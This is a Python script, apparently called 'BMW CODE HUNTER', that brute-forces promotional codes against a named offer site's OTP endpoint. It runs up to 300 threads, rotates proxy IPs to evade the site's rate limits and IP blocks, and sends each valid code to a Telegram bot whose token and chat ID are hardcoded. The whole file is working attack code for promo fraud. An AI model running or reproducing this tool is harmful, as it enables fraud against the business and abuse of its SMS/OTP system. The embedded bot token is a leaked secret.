import requests
import random
import sys
import time
import threading
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

try:
    from colorama import init, Fore
    init(autoreset=True)
except ImportError:
    class Fore:
        RED='\033[91m'; GREEN='\033[92m'; YELLOW='\033[93m'
        BLUE='\033[94m'; MAGENTA='\033[95m'; CYAN='\033[96m'
        WHITE='\033[97m'; RESET='\033[0m'

# ==================== CONFIG ====================
API_URL          = "https://grainotch.theofferclub.in/home/generateOTP"
THREADS          = 100
REQUEST_TIMEOUT  = 10
MAX_RETRIES      = 5     # retry on proxy/connection errors with fresh IP
RECHECK_INTERVAL = 60

HEADERS = {
    "User-Agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept":       "application/json",
    "Origin":       "https://grainotch.theofferclub.in",
    "Referer":      "https://grainotch.theofferclub.in/"
}

# ==================== DATAIMPULSE PROXY ====================
PROXY_USER = ""
PROXY_PASS = ""
PROXY_HOST = ""

def get_proxies():
    sid = random.randint(100000, 999999)
    url = f"http://{PROXY_USER}__sid.{sid}:{PROXY_PASS}@{PROXY_HOST}"
    return {"http": url, "https": url}

# ==================== CODE PATTERNS ====================
ALLOWED_LETTERS = ['A','B','C','D','E','F','G','H','J','K','M','N','P','R','T','U','V','X','Y']
ALLOWED_DIGITS  = ['2','3','4','6','7','8','9']
ALLOWED_ALNUM   = ALLOWED_LETTERS + ALLOWED_DIGITS

def _p1(): return "BMW" + ''.join(random.choices(ALLOWED_DIGITS,  k=3)) + ''.join(random.choices(ALLOWED_LETTERS, k=4))
def _p2(): return ("BMW"
    + random.choice(ALLOWED_LETTERS) + random.choice(ALLOWED_DIGITS)
    + random.choice(ALLOWED_LETTERS) + random.choice(ALLOWED_LETTERS)
    + random.choice(ALLOWED_DIGITS)  + random.choice(ALLOWED_LETTERS)
    + random.choice(ALLOWED_DIGITS))
def _p3(): return "BMW" + ''.join(random.choices(ALLOWED_ALNUM,   k=7))
def _p4(): return "BMW" + ''.join(random.choices(ALLOWED_LETTERS, k=7))

PATTERN_POOL = [_p2]*60 + [_p1]*25 + [_p4]*8 + [_p3]*7

def generate_code():
    return random.choice(PATTERN_POOL)()

# ==================== TELEGRAM ====================
TG_BOT_TOKEN = "8712636762:AAFjdC74yWwOaNwTFm0pRAySHvTdb7V3LOE"
TG_CHAT_ID   = "-1003749688767"

def tg_send_valid(phone, code, msg):
    def _send():
        try:
            text = (f"\u2705 <b>VALID CODE FOUND!</b>\n\n"
                    f"\U0001f4f1 <b>Phone:</b> <code>{phone}</code>\n"
                    f"\U0001f3af <b>Code:</b> <code>{code}</code>\n"
                    f"\U0001f4ac <b>Msg:</b> {msg}")
            requests.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text, "parse_mode": "HTML"},
                timeout=8
            )
        except Exception:
            pass
    threading.Thread(target=_send, daemon=True).start()

# ==================== FILES ====================
CHECK_FILE = "check.txt"
VALID_FILE = "valid_codes.txt"

_file_lock    = threading.Lock()
_check_buffer = []
checked_codes = set()

def load_checked():
    try:
        with open(CHECK_FILE) as f:
            return set(l.strip() for l in f if l.strip())
    except FileNotFoundError:
        return set()

def mark_checked(code):
    with _file_lock:
        if code not in checked_codes:
            checked_codes.add(code)
            _check_buffer.append(code)

def flush_checked():
    with _file_lock:
        if _check_buffer:
            with open(CHECK_FILE, "a") as f:
                f.write("\n".join(_check_buffer) + "\n")
            _check_buffer.clear()

# ==================== STATS ====================
stats      = {"total": 0, "valid": 0, "invalid": 0, "errors": 0, "rechecked": 0}
stats_lock = threading.Lock()
print_lock = threading.Lock()
stop_flag  = False

ip_block_queue = []
ib_lock        = threading.Lock()

def add_ip_block(code):
    with ib_lock:
        ip_block_queue.append(code)

def drain_ip_blocks():
    with ib_lock:
        codes = list(ip_block_queue)
        ip_block_queue.clear()
    return codes

# ==================== CORE CHECKER ====================
def check_one(phone, code, is_recheck=False):
    if stop_flag:
        return

    resp = None
    last_exc = None

    # Retry loop — fresh proxy IP each attempt = near-zero final errors
    for attempt in range(1, MAX_RETRIES + 1):
        try:
            resp = requests.post(
                API_URL,
                data={"phone": phone, "ccode": code},
                headers=HEADERS,
                proxies=get_proxies(),
                timeout=REQUEST_TIMEOUT
            )
            last_exc = None
            break   # success
        except Exception as e:
            last_exc = e
            time.sleep(0.2 * attempt)   # brief back-off before retry

    if last_exc is not None or resp is None:
        # All retries exhausted — still count as error but don't lose the code
        with stats_lock:
            stats["total"]  += 1
            stats["errors"] += 1
        return

    if resp.status_code in (403, 429):
        add_ip_block(code)
        with stats_lock:
            stats["total"]  += 1
            stats["errors"] += 1
        with print_lock:
            print(f"{Fore.YELLOW}⚠️  {code} → IP BLOCK {resp.status_code} (requeued)")
        return

    try:
        j = resp.json()
    except Exception:
        with stats_lock:
            stats["total"]  += 1
            stats["errors"] += 1
        return

    api_stat = j.get("status", "")
    msg      = j.get("msg1", "") or j.get("message", "")
    is_valid = (api_stat == "success")

    with stats_lock:
        stats["total"] += 1
        if is_valid:
            stats["valid"] += 1
        else:
            stats["invalid"] += 1
        if is_recheck:
            stats["rechecked"] += 1
        t = stats["total"]

    if is_valid:
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open(VALID_FILE, "a") as f:
            f.write(f"{code} | {phone} | {ts}\n")
        with print_lock:
            print(f"{Fore.GREEN}✅ VALID: {code}  |  📱 {phone}  |  {msg}")
        tg_send_valid(phone, code, msg)
    else:
        tag = f"{Fore.CYAN}[R] " if is_recheck else ""
        with print_lock:
            print(f"{Fore.RED}❌ {tag}[{t}] {code} → {msg[:60]}")

    mark_checked(code)

# ==================== SPEED MONITOR ====================
def speed_monitor():
    last_real = 0
    last_t    = time.time()
    while not stop_flag:
        time.sleep(5)
        now_t    = time.time()
        now_real = stats["valid"] + stats["invalid"]
        spd      = (now_real - last_real) / max(now_t - last_t, 0.001)
        last_real, last_t = now_real, now_t
        flush_checked()
        ib = len(ip_block_queue)
        with print_lock:
            print(
                f"{Fore.CYAN}━━ ⚡{spd:.0f}/s ({spd*60:.0f}/min)  "
                f"{Fore.GREEN}Valid:{stats['valid']}  "
                f"{Fore.RED}Invalid:{stats['invalid']}  "
                f"{Fore.YELLOW}Err:{stats['errors']}  "
                f"{Fore.MAGENTA}IPQ:{ib} ━━"
            )

# ==================== MAIN ====================
def print_banner():
    text = "  ⚡  B Y   S A N Y  X  S T A R  ⚡"
    colors = [Fore.CYAN, Fore.MAGENTA, Fore.YELLOW, Fore.GREEN, Fore.RED, Fore.BLUE]
    print()
    for i, ch in enumerate(text):
        print(colors[i % len(colors)] + '\033[1m' + ch, end='', flush=True)
    print('\033[0m')
    print()


def main():
    global checked_codes, stop_flag

    print_banner()

    print(Fore.MAGENTA + "=" * 60)
    print(Fore.CYAN    + "   BMW CODE HUNTER — 100 threads, retry on error")
    print(Fore.MAGENTA + "=" * 60)

    phone = input(f"{Fore.YELLOW}📱 Phone number: ").strip()
    while not phone.isdigit():
        print(Fore.RED + "Digits only.")
        phone = input(f"{Fore.YELLOW}📱 Phone number: ").strip()

    max_input = input(f"{Fore.YELLOW}🔢 Codes to check? (0 = infinite): ").strip()
    max_codes = None
    if max_input not in ("0", "", "infinite"):
        try:
            max_codes = int(max_input)
        except ValueError:
            max_codes = None

    thread_input = input(f"{Fore.YELLOW}🧵 Threads (default {THREADS}): ").strip()
    try:
        threads = int(thread_input) if thread_input else THREADS
        threads = max(10, min(threads, 300))
    except ValueError:
        threads = THREADS

    checked_codes = load_checked()
    print(f"{Fore.CYAN}[+] Loaded {len(checked_codes)} already-checked codes")
    open(VALID_FILE, "a").close()

    print(Fore.GREEN  + f"\n🚀 Starting — {threads} threads, {MAX_RETRIES} retries/code")
    print(Fore.CYAN   + f"Phone  : {phone}")
    print(Fore.CYAN   + f"Limit  : {'∞' if max_codes is None else max_codes}")
    print(Fore.YELLOW + "Press Ctrl+C to stop.\n")

    threading.Thread(target=speed_monitor, daemon=True).start()

    start     = datetime.now()
    count     = 0
    last_rchk = time.time()

    try:
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {}

            while True:
                if max_codes is not None and count >= max_codes:
                    break

                # IP-block recheck
                if time.time() - last_rchk >= RECHECK_INTERVAL:
                    for rc in drain_ip_blocks():
                        f = executor.submit(check_one, phone, rc, True)
                        futures[f] = rc
                    last_rchk = time.time()

                # Fill pipeline to threads*3 ahead
                while len(futures) < threads * 3:
                    if max_codes is not None and count >= max_codes:
                        break
                    code = generate_code()
                    if code in checked_codes:
                        continue
                    f = executor.submit(check_one, phone, code)
                    futures[f] = code
                    count += 1

                done = [f for f in list(futures) if f.done()]
                for f in done:
                    futures.pop(f, None)

                if not done:
                    time.sleep(0.01)

    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}⏹ Stopping...")

    stop_flag = True
    flush_checked()

    elapsed  = (datetime.now() - start).total_seconds()
    real     = stats['valid'] + stats['invalid']
    avg_spd  = real / max(elapsed, 1)

    print("\n" + "=" * 60)
    print(f"{Fore.GREEN}✅ Done!")
    print(f"{Fore.CYAN}Time        : {elapsed:.0f}s  |  Avg: {avg_spd:.0f}/s ({avg_spd*60:.0f}/min)")
    print(f"{Fore.GREEN}Valid       : {stats['valid']}  →  {VALID_FILE}")
    print(f"{Fore.RED}Invalid     : {stats['invalid']}")
    print(f"{Fore.YELLOW}Errors      : {stats['errors']}")
    print(f"{Fore.MAGENTA}Rechecked   : {stats['rechecked']}")

    if stats['valid'] > 0:
        print(f"\n{Fore.GREEN}Valid Codes:")
        try:
            with open(VALID_FILE) as f:
                for line in f:
                    if line.strip():
                        print(f"  ✅ {line.strip()}")
        except Exception:
            pass
    print("=" * 60)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
